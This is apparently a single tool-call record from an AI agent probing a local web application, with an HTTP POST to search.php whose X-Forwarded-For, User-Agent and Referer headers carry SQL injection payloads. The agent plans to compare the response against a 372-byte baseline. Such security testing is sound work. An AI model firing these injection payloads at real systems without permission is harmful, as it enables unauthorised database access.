# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, if response differs from 372B baseline then header injection viable; same 372B means headers not processed into query","directly_call_identifier":"http_header_injection_xff_search","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"X-Forwarded-For: 127.0.0.1' OR '1'='1\nUser-Agent: admin' OR 1=1--\nReferer: http://127.0.0.1:8080/search.php?id=1 UNION SELECT 1","https":"auto","method":"POST","post-params":"username=admin","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8080/search.php"}}
```

